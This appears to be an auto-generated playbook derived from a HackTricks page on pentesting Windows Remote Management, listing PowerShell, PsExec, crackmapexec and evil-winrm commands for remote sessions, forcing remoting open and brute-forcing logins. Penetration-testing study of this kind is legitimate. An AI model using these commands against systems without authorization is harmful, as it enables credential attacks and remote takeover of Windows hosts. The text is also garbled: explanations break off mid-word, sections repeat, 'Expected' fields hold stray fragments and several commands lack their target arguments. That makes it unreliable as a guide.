# 5985,5986 - Pentesting WinRM

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42146F4BF6561685`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/5985-5986-pentesting-winrm.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/5985-5986-pentesting-winrm.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Windows Remote Management (WinRM).aspx) is highlighted as a protocol by Microsoft that enables the remote management of Windows systems through HTTP(S), leveraging SOAP in the process. It's fundamentally powered by WMI, presenting itself as an HTTP-based interface for WMI operations. The presence of WinRM on a machine allows for straightforward remote administration via PowerShell, akin to how SSH works for other operating systems. To determine if WinRM is operational, checking for the opening of specific ports is recommended: 5985/tcp (HTTP) 5986/tcp (HTTPS) An open port from the list above signifies that WinRM has been set up, thus permitting attempts to initiate a remote session.

## Concept

Windows Remote Management (WinRM).aspx) is highlighted as a protocol by Microsoft that enables the remote management of Windows systems through HTTP(S), leveraging SOAP in the process. It's fundamentally powered by WMI, presenting itself as an HTTP-based interface for WMI operations. The presence of WinRM on a machine allows for straightforward remote administration via PowerShell, akin to how SSH works for other operating systems. To determine if WinRM is operational, checking for the opening of specific ports is recommended: 5985/tcp (HTTP) 5986/tcp (HTTPS) An open port from the list above signifies that WinRM has been set up, thus permitting attempts to initiate a remote session.

## Objective

Reproduce the documented solution for 5985,5986 - Pentesting WinRM and recover the flag.

## Prerequisites

- Install: gem install evil-winrm; sudo gem install winrm winrm-fs colorize stringio

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initiating a WinRM Session
- Initiating a WinRM Session** (command 2)
- Test if configured
- Execute a command

## Tools

python, file, john, hydra, git, docker, crackmapexec, evil-winrm, sherlock

## Phases

### analysis: **Initiating a WinRM Session**

To configure PowerShell for WinRM, Microsoft's Enable-PSRemoting cmdlet comes into play, setting up the computer to accept remote PowerShell commands. With elevated PowerShell access, the following commands can be executed to enable this functionality and designate any host as trusted: This approach involves adding a wildcard to the trustedhosts configuration, a step that requires cautious consideration due to its implications. It's also noted that altering the network type from "Public" to "Wor

```bash
Enable-PSRemoting -Force
Set-Item wsman:\localhost\client\trustedhosts *
```

### analysis: **Initiating a WinRM Session** (command 2)

To configure PowerShell for WinRM, Microsoft's Enable-PSRemoting cmdlet comes into play, setting up the computer to accept remote PowerShell commands. With elevated PowerShell access, the following commands can be executed to enable this functionality and designate any host as trusted: This approach involves adding a wildcard to the trustedhosts configuration, a step that requires cautious consideration due to its implications. It's also noted that altering the network type from "Public" to "Wor

```bash
wmic /node: process call create "powershell enable-psremoting -force"
```

### analysis: Test if configured

To verify the setup of your attack machine, the Test-WSMan command is utilized to check if the target has WinRM configured properly. By executing this command, you should expect to receive details concerning the protocol version and wsmid, indicating successful configuration. Below are examples demonstrating the expected output for a configured target versus an unconfigured one: For a target that is properly configured, the output will look similar to this: The response should contain informatio

```bash
Test-WSMan
```

**Expected:** output will look similar to this: The response should contain information about the protocol version and wsmid, signifying that WinRM is set up correctly.

### analysis: Execute a command

To execute ipconfig remotely on a target machine and view its output do: You can also execute a command of your current PS console via _Invoke-Command_. Suppose that you have locally a function called _enumeration_ and you want to execute it in a remote computer, you can do:

```bash
Invoke-Command -computername computer-name.domain.tld -ScriptBlock {ipconfig /all} [-credential DOMAIN\username]
```

**Expected:** output do: You can also execute a command of your current PS console via _Invoke-Command_.

### analysis: Execute a command (command 2)

To execute ipconfig remotely on a target machine and view its output do: You can also execute a command of your current PS console via _Invoke-Command_. Suppose that you have locally a function called _enumeration_ and you want to execute it in a remote computer, you can do:

```bash
Invoke-Command -ComputerName  -ScriptBLock ${function:enumeration} [-ArgumentList "arguments"]
```

**Expected:** output do: You can also execute a command of your current PS console via _Invoke-Command_.

### analysis: Get a PS session

To get an interactive PowerShell shell use Enter-PSSession: The session will run in a new process (wsmprovhost) inside the "victim"

```bash
#If you need to use different creds
$password=<REDACTED_SECRET> 'Stud41Password@123' -Asplaintext -force
## Note the ".\" in the suername to indicate it's a local user (host domain)
$creds2=New-Object System.Management.Automation.PSCredential(".\student41", $password)

# Enter
Enter-PSSession -ComputerName dcorp-adminsrv.dollarcorp.moneycorp.local [-Credential username]
## Bypass proxy
Enter-PSSession -ComputerName {target_ip} -Credential $creds -SessionOption (New-PSSessionOption -ProxyAccessType NoProxyServer)
# Save session in var
$sess = New-PSSession -ComputerName {target_ip} -Credential $creds -SessionOption (New-PSSessionOption -ProxyAccessType NoProxyServer)
Enter-PSSession $sess
## Background current PS session
Exit-PSSession # This will leave it in background if it's inside an env var (New-PSSession...)
```

### analysis: **Forcing WinRM Open**

To use PS Remoting and WinRM but the computer isn't configured, you could enable it with:

```bash
.\PsExec.exe \\computername -u domain\username -p password -h -d powershell.exe "enable-psremoting -force"
```

### analysis: Saving and Restoring sessions

This won't work if the the language is constrained in the remote computer. Inside this sessions you can load PS scripts using _Invoke-Command_

```bash
#If you need to use different creds
$password=<REDACTED_SECRET> 'Stud41Password@123' -Asplaintext -force
## Note the ".\" in the suername to indicate it's a local user (host domain)
$creds2=New-Object System.Management.Automation.PSCredential(".\student41", $password)

#You can save a session inside a variable
$sess1 = New-PSSession -ComputerName  [-SessionOption (New-PSSessionOption -ProxyAccessType NoProxyServer)]
#And restore it at any moment doing
Enter-PSSession -Session $sess1
```

### analysis: Saving and Restoring sessions (command 2)

This won't work if the the language is constrained in the remote computer. Inside this sessions you can load PS scripts using _Invoke-Command_

```bash
Invoke-Command -FilePath C:\Path\to\script.ps1 -Session $sess1
```

### analysis: Errors

If you find the following error: enter-pssession : Connecting to remote server {target_ip} failed with the following error message : The WinRM client cannot process the request. If the authentication scheme is different from Kerberos, or if the client computer is not joined to a domain, then HTTPS transport must be used or the destination machine must be added to the TrustedHosts configuration setting. Use winrm.cmd to configure TrustedHosts. Note that computers in the TrustedHosts list might n

```ruby
winrm quickconfig
winrm set winrm/config/client '@{TrustedHosts="Computer1,Computer2"}'
```

### exploitation: Brute Force

Be careful, brute-forcing winrm could block users.

```ruby
#Brute force
crackmapexec winrm  -d  -u usernames.txt -p passwords.txt

#Just check a pair of credentials
# Username + Password + CMD command execution
crackmapexec winrm  -d  -u  -p  -x "whoami"
# Username + Hash + PS command execution
crackmapexec winrm  -d  -u  -H  -X '$PSVersionTable'
#Crackmapexec won't give you an interactive shell, but it will check if the creds are valid to access winrm
```

### analysis: Using evil-winrm

Read documentation on its github: https://github.com/Hackplayers/evil-winrm To use evil-winrm to connect to an IPv6 address create an entry inside _/etc/hosts_ setting a domain name to the IPv6 address and connect to that domain.

```ruby
gem install evil-winrm
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/5985-5986-pentesting-winrm.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/5985-5986-pentesting-winrm.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
